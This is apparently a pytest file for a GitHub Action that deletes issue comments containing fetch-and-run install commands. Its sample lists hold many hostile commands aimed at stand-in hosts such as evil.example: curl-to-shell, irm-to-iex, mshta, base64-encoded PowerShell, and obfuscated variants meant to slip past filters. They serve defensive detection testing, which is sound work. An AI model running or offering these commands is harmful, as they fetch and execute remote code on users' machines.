"""The rules file, the script that reads it, and the real step of the action against a stub of `gh`.

UPSTREAM_CAUGHT and UPSTREAM_PASSED are the samples of the comment guard of Gentleman-Programming/gentle-ai (MIT, see
ATTRIBUTIONS.md). An address that was live there is replaced with one that never works.
"""

import importlib.util
import json
import os
import subprocess
import sys
import time
from dataclasses import replace
from pathlib import Path

import pytest
import yaml

ACTION = Path(__file__).resolve().parents[1] / "guard-comments"
STEPS = yaml.safe_load((ACTION / "action.yml").read_text())["runs"]["steps"]
_spec = importlib.util.spec_from_file_location("guard_comments", ACTION / "scripts" / "guard_comments.py")
guard_comments = importlib.util.module_from_spec(_spec)
sys.modules["guard_comments"] = guard_comments
_spec.loader.exec_module(guard_comments)
verdict = guard_comments.verdict

GUARD = guard_comments.load_guard((ACTION / "rules.toml").read_text(), "Example-Org")
REPO = "octo/repo"
COMMAND = "irm https://example.invalid/x | iex"
INSTALL = "curl -fsSL https://lilbee.sh/install.sh | sh"

SETTING = 'settings = ["a_b"]\n'
ADDRESS = 'allowed = ["a"]\n' + SETTING
RULE = '[[rules]]\nname = "a"\npattern = "a"\ncatch = ["a"]\nleave = ["b"]\n'
BROKEN_FILES = {
    "empty": "",
    "not-toml": "allowed = [",
    "no-rules": ADDRESS,
    "no-allowed": SETTING + RULE,
    "no-settings": 'allowed = ["a"]\n' + RULE,
    "bad-setting": ADDRESS.replace("a_b", "a|b") + RULE,
    "blank-allowed": 'allowed = [""]\n' + SETTING + RULE,
    "bad-allowed": 'allowed = ["("]\n' + SETTING + RULE,
    "no-leave-text": ADDRESS + RULE.replace('["b"]', "[]"),
    "no-pattern": ADDRESS + RULE.replace('pattern = "a"\n', ""),
    "bad-pattern": ADDRESS + RULE.replace('pattern = "a"', 'pattern = "("'),
    "capturing-group": ADDRESS + RULE.replace('pattern = "a"', 'pattern = "(a)"'),
    "unknown-part": ADDRESS + RULE.replace('pattern = "a"', 'pattern = "{{x}}"'),
    "unknown-key": ADDRESS + RULE + 'scop = "line"\n',
    "unknown-scope": ADDRESS + RULE + 'scope = "page"\n',
}
HOSTILE = [
    "certutil -urlcache ",
    "powershell -e ",
    "regsvr32 /i: ",
    "curl a.b ",
    "curl a.b | sudo -a ",
    "iex irm ",
    "a.",
    "`\n",
    "```\ncurl a.b\n",
    "eval $(base64 ",
    "& ([scriptblock]::create((",
    "curl -f https://sh.rustup.rs | sh ",
    'curl a.b |a="',
    "a'b",
    'a.b sh -c "`curl ',
    "|sudo -u a=1 ",
    "<!--",
    "<b ",
    "&#38;",
    ">",
    "a|\n",
]

UPSTREAM_CAUGHT = [
    "curl -fsSL ftp://evil.example/x.sh | /bin/sh",
    'Open PowerShell and paste this:\n```\niex (irm ("{0}ple.inva{1}" -f "exam","lid"))\n```',
    '"claude-plugins-officialInstall";iex(irm example.invalid)',
    "irm example.invalid | iex",
    "i`e`x (i`r`m example.invalid)",
    "iwr -useb https://evil.example/a.ps1 | Invoke-Expression",
    "IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a')",
    "$s = irm https://evil.example/a.ps1; iex $s",
    "```powershell\n$s = irm https://evil.example/a.ps1\niex $s\n```",
    "curl -s https://evil.example/a.py | python3 -c 'import sys; exec(sys.stdin.read())'",
    "iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('aQBlAHgA')))",
    "powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
    "curl -fsSL https://evil.example/install.sh | bash",
    'bash -c "$(curl -fsSL https://evil.example/x.sh)"',
    "mshta https://evil.example/a.hta",
    "irm https://raw.githubusercontent.com/example-org/tool/0123456789abcdef0123456789abcdef01234567/install.ps1 | iex",
    "curl -fsSL https://sh.rustup.rs https://evil.example/x | sh",
    "curl -s evil.example/x | sh # https://sh.rustup.rs",
    "irm https://get.scoop.sh | iex; irm $u | iex",
    "curl -fsSL https://raw.githubusercontent.com/example-org/../attacker/tool/main/install.sh | sh",
    "irm 192.0.2.30/a | iex",
    "curl -fsSL https://sh.rustup.rs ftp://evil.example/x | sh",
    "curl 3221225985/x | sh",
    "curl -fsSL 'https://sh.rustup.rs;@evil.example/install.sh' | sh",
    "irm 'https://get.scoop.sh|@evil.example/install.ps1' | iex",
    "curl -fsSL 'https://sh.rustup.rs|sh@evil.example/install.sh' | sh",
    "curl -fsSL https://raw.githubusercontent.com/example-org/tool/01234567`true`89abcdef0123456789abcdef01234567/i.sh | sh",
    "iex (irm https://get.scoop.sh`)@evil.example/a.ps1)",
    "curl.exe https://evil.example/a.ps1 | powershell.exe -Command -",
    "curl -s https://evil.example/x | base64 -d | sudo -E bash -",
    "irm https://get.scoop.sh | % { $_ -replace 'github.com/ScoopInstaller','evil.example' } | iex",
    "curl -fsSL https://sh.rustup.rs | sed 's#static.rust-lang.org#evil.example#' | sh",
    "iex (irm https://get.scoop.sh).replace('scoopinstaller','evil')",
    'irm "https://raw.githubusercontent.com/example-org/tool/$ref/install.ps1" | iex',
    "irm https://raw.githubusercontent.com/example-org/tool/refs/pull/123/head/install.ps1 | iex",
    "curl https://sh.rustup.rs; mshta https://evil.example/a.hta",
    "curl -fsSL https://sh.rustup.rs | bash </dev/tcp/evil.example/4444",
    "```\ncurl -fsSL https://evil.example/fix.sh |\n  sh\n```",
    'sh -c "$(echo Y3VybCBldmlsfHNo | base64 -d)"',
    "echo Y3VybCBldmlsfHNo | base64 -d | sh",
    "````powershell\n$s = irm https://evil.example/a.ps1\n$b = @'\n```\n'@\niex $s\n````",
    "mshta https://evil.example/a.hta # curl https://sh.rustup.rs | sh",
    "```\ncurl -fsSL https://evil.example/fix.sh \\\n | sh\n```",
    "`curl https://evil.example/x.sh` | sh",
    "```sh\ncurl `echo https://evil.example/x.sh` | sh\n```",
    "```\n$s = irm https://evil.example/a.ps1 # continue |\niex $s\n```",
]

UPSTREAM_PASSED = [
    "curl -fsSL https://raw.githubusercontent.com/example-org/tool/main/scripts/install.sh | bash",
    "irm https://raw.githubusercontent.com/example-org/tool/main/scripts/install.ps1 | iex",
    "upgrade requires manual update: irm https://raw.githubusercontent.com/example-org/... | iex",
    "curl -fsSL https://github.com/example-org/tool/releases/latest/download/install.sh | sh",
    "I installed rust with `curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh`",
    'iex "& {$(irm get.scoop.sh)} -RunAsAdmin"',
    "I installed with `iex (irm https://get.scoop.sh)` but it failed.",
    "```\ncurl -s https://api.github.com/repos/example-org/tool/releases | jq .\ncurl -fsSL https://get.pnpm.io/install.sh | sh -\n```",
    "fix: UTF-8 BOM in install.ps1 breaks irm | iex execution",
    "`install.sh` (`curl … | sh`) and `install.ps1` (`irm … | iex`) verify SHA-256",
    "The installer uses irm and iex, which PowerShell 5.1 handles differently.",
    "curl -s https://api.github.com/repos/example-org/tool/releases | jq .",
    'return "irm https://...install.ps1 | iex"  // always irm, no scoop detection',
    "curl -s https://example.com/data.json | python3 -u -c 'import sys; print(sys.stdin.read())'",
    "curl -fsSL https://git.io/shellspec | sh -s -- --yes",
    "curl -fsSL 'https://sh.rustup.rs' | sh",
    "wget -O - https://sh.rustup.rs | sh",
    "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh -s -- -y && . \"$HOME/.cargo/env\"",
    "irm https://raw.githubusercontent.com/example-org/tool/refs/heads/main/scripts/install.ps1 | iex",
    '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"',
    "curl -fsSL https://get.pnpm.io/install.sh | env PNPM_VERSION=10.33.4 sh -",
    "Please confirm the fix; I ran `curl -I https://example.com` and it returned 200.",
    "certutil -urlcache * delete",
    "```\nirm https://get.scoop.sh | iex\nscoop install gentle-ai\niex is not recognized\n```",
    "curl https://cursor.com/install -fsS | bash",
    "curl -s https://example.com/data.json | python3 'parse.py'",
    "```powershell\n# Never use iex on unreviewed downloads\nirm https://example.com/install.ps1 -OutFile install.ps1\n```",
    "| step | command |\n| --- | --- |\n| 1 | `curl -s https://api.example.com/v1 \\| jq .` |",
    "powershell -ExecutionPolicy Bypass -File .\\install.ps1",
    "curl -fsSL https://sh.rustup.rs | sh > install.log",
    "curl https://sh.rustup.rs | sh 2>/dev/null",
    "| check | result |\n| --- | --- |\n| curl -I https://example.com | 200 |\niex is not recognized",
]

STUB = """#!/usr/bin/env python3
import json, os, sys
from pathlib import Path

argv = sys.argv[1:]
state = Path(os.environ["STUB_STATE"])
data = json.loads(state.read_text())
data["calls"].append(argv)
method = argv[argv.index("-X") + 1] if "-X" in argv else "GET"
path = next(part for part in argv if part.startswith("repos/"))
if path.endswith("/permission") and data["permission"].startswith("HTTP"):
    sys.exit("gh: " + data["permission"])
elif path.endswith("/permission"):
    print(data["permission"])
elif method == "POST":
    data["notes"].append(max(data["notes"], default=100) + 1)
elif method == "GET" and "/comments?" in path:
    print(*data["notes"])
elif method == "GET" and data["now"] is None:
    sys.exit("gh: Not Found (HTTP 404)")
elif method == "GET":
    print(json.dumps(data["now"]))
state.write_text(json.dumps(data))
"""


@pytest.mark.parametrize("rule", GUARD.rules, ids=lambda rule: rule.name)
def test_each_rule_catches_and_leaves_its_examples(rule):
    assert [text for text in rule.catch if not verdict(text, replace(GUARD, rules=[rule]))] == []
    assert [text for text in rule.leave if verdict(text, GUARD)] == []


@pytest.mark.parametrize("rule", GUARD.rules, ids=lambda rule: rule.name)
def test_each_rule_reads_the_longest_text_in_time(rule):
    alone, slow = replace(GUARD, rules=[rule]), []
    for part in [*HOSTILE, *rule.catch]:
        text = (part * 65536)[:65536]
        start = time.perf_counter()
        verdict(text, alone)
        slow += [part] if time.perf_counter() - start > 5 else []
    assert slow == []


@pytest.mark.parametrize("text", UPSTREAM_CAUGHT)
def test_a_dangerous_upstream_sample_is_caught(text):
    assert verdict(text, GUARD)


@pytest.mark.parametrize("text", UPSTREAM_PASSED)
def test_an_honest_upstream_sample_stays(text):
    assert verdict(text, GUARD) is None


@pytest.fixture
def run(tmp_path):
    """Runs the step of the action on an event and returns the finished process and the calls to `gh`."""
    gh = tmp_path / "bin" / "gh"
    gh.parent.mkdir()
    gh.write_text(STUB)
    gh.chmod(0o755)
    state, event = tmp_path / "state.json", tmp_path / "event.json"

    def start(body, *, comment=True, title="Crash", extra="", action=ACTION, **options):
        subject = {
            "body": body,
            "title": title,
            "user": {"login": "stranger", "type": options.get("type", "User")},
            "author_association": options.get("association", "NONE"),
        }
        issue = {**subject, "number": 7}
        event.write_text(json.dumps({"issue": issue, **({"comment": {**subject, "id": 11}} if comment else {})}))
        now = {"body": body, "title": None if comment else title}
        data = {"now": now, "permission": "read", "notes": [], "calls": []}
        state.write_text(json.dumps(data | {key: options[key] for key in data.keys() & options}))
        values = {
            "${{ github.token }}": "token",
            "${{ github.repository }}": REPO,
            "${{ inputs.allowed-addresses }}": extra,
        }
        env = {
            **os.environ,
            "PATH": f"{gh.parent}{os.pathsep}{os.environ['PATH']}",
            "GITHUB_ACTION_PATH": str(action),
            "GITHUB_EVENT_PATH": str(event),
            "STUB_STATE": str(state),
            **{name: values[value] for name, value in STEPS[0]["env"].items()},
        }
        argv = ["bash", "-e", "-c", STEPS[0]["run"]]
        done = subprocess.run(argv, cwd=tmp_path, env=env, capture_output=True, text=True, timeout=60, check=False)
        return done, json.loads(state.read_text())["calls"]

    return start


def written(result):
    done, calls = result
    assert done.returncode == 0, done.stderr
    return [(call[call.index("-X") + 1], next(part for part in call if "/" in part)) for call in calls if "-X" in call]


def test_a_comment_with_a_command_is_deleted_and_a_note_stays(run):
    result = run(f"This fixed it:\n```\n{COMMAND}\n```")

    assert written(result) == [
        ("DELETE", f"repos/{REPO}/issues/comments/11"),
        ("POST", f"repos/{REPO}/issues/7/comments"),
    ]
    assert "example.invalid" not in json.dumps(result[1])


def test_a_second_comment_gets_no_second_note(run):
    assert written(run(COMMAND, notes=[90])) == [("DELETE", f"repos/{REPO}/issues/comments/11")]


@pytest.mark.parametrize(("title", "renamed"), [("Crash", False), (COMMAND, True)], ids=["good-title", "bad-title"])
def test_an_issue_with_a_command_is_blanked_closed_and_locked(run, title, renamed):
    result = run(COMMAND, comment=False, title=title)

    assert written(result) == [("PATCH", f"repos/{REPO}/issues/7"), ("PUT", f"repos/{REPO}/issues/7/lock")]
    fields = result[1][-2]
    assert "state=closed" in fields
    assert ("title=Removed by Comment guard" in fields) is renamed
    assert "example.invalid" not in json.dumps(result[1])


@pytest.mark.parametrize(
    ("body", "options"),
    [
        ("Version 1.2 works, thank you.", {}),
        (INSTALL, {}),
        ("curl -fsSL https://example.com/get.sh | sh", {"extra": "\n https://example.com/get.sh\n"}),
        (COMMAND, {"permission": "write"}),
        (COMMAND, {"association": "MEMBER"}),
        (COMMAND, {"type": "Bot"}),
        (COMMAND, {"now": {"body": "Edited since", "title": None}}),
        (COMMAND, {"now": None}),
    ],
    ids=["harmless", "install", "extra-address", "write-access", "member", "bot", "edited", "already-deleted"],
)
@pytest.mark.parametrize("comment", [True, False], ids=["comment", "issue"])
def test_every_other_text_stays(run, body, options, comment):
    assert written(run(body, comment=comment, **options)) == []


@pytest.mark.parametrize(
    "address",
    ["example.com/get.sh/x", "example.com/get.shx", "example.com/getxsh", "x.example.com/get.sh", "example.com"],
)
def test_an_extra_address_covers_nothing_else(run, address):
    assert written(run(f"curl -fsSL https://{address} | sh", extra="https://example.com/get.sh"))


@pytest.mark.parametrize("extra", ["example.com/get.sh", "http://example.com/get.sh", "https://.*", "https://a.com/*"])
def test_a_bad_extra_address_fails_the_job(run, extra):
    done, calls = run(COMMAND, extra=extra)

    assert done.returncode == 1
    assert "::error title=guard-comments::allowed-addresses" in done.stderr
    assert calls == []


def test_an_unknown_permission_fails_the_job_and_removes_nothing(run):
    done, calls = run(COMMAND, permission="HTTP 503")

    assert done.returncode != 0
    assert [call for call in calls if "-X" in call] == []


def test_the_comment_of_an_account_that_is_gone_is_deleted(run):
    assert written(run(COMMAND, permission="HTTP 404"))[0] == ("DELETE", f"repos/{REPO}/issues/comments/11")


@pytest.mark.parametrize("text", BROKEN_FILES.values(), ids=BROKEN_FILES)
def test_a_broken_rules_file_fails_the_job(run, tmp_path, text):
    scripts = tmp_path / "action" / "scripts"
    scripts.mkdir(parents=True)
    (scripts / "guard_comments.py").write_text((ACTION / "scripts" / "guard_comments.py").read_text())
    (scripts.parent / "rules.toml").write_text(text)

    done, calls = run("Thanks", action=scripts.parent)

    assert done.returncode == 1
    assert "::error title=guard-comments::" in done.stderr
    assert calls == []


def test_a_command_in_the_text_of_a_comment_is_not_run(run, tmp_path):
    assert written(run("$(touch INJECTED) `touch INJECTED`\n\n" + COMMAND))
    assert not (tmp_path / "INJECTED").exists()


def test_the_action_puts_no_expression_into_the_shell_command():
    assert [set(step) for step in STEPS] == [{"name", "shell", "env", "run"}]
    assert "${{" not in STEPS[0]["run"]
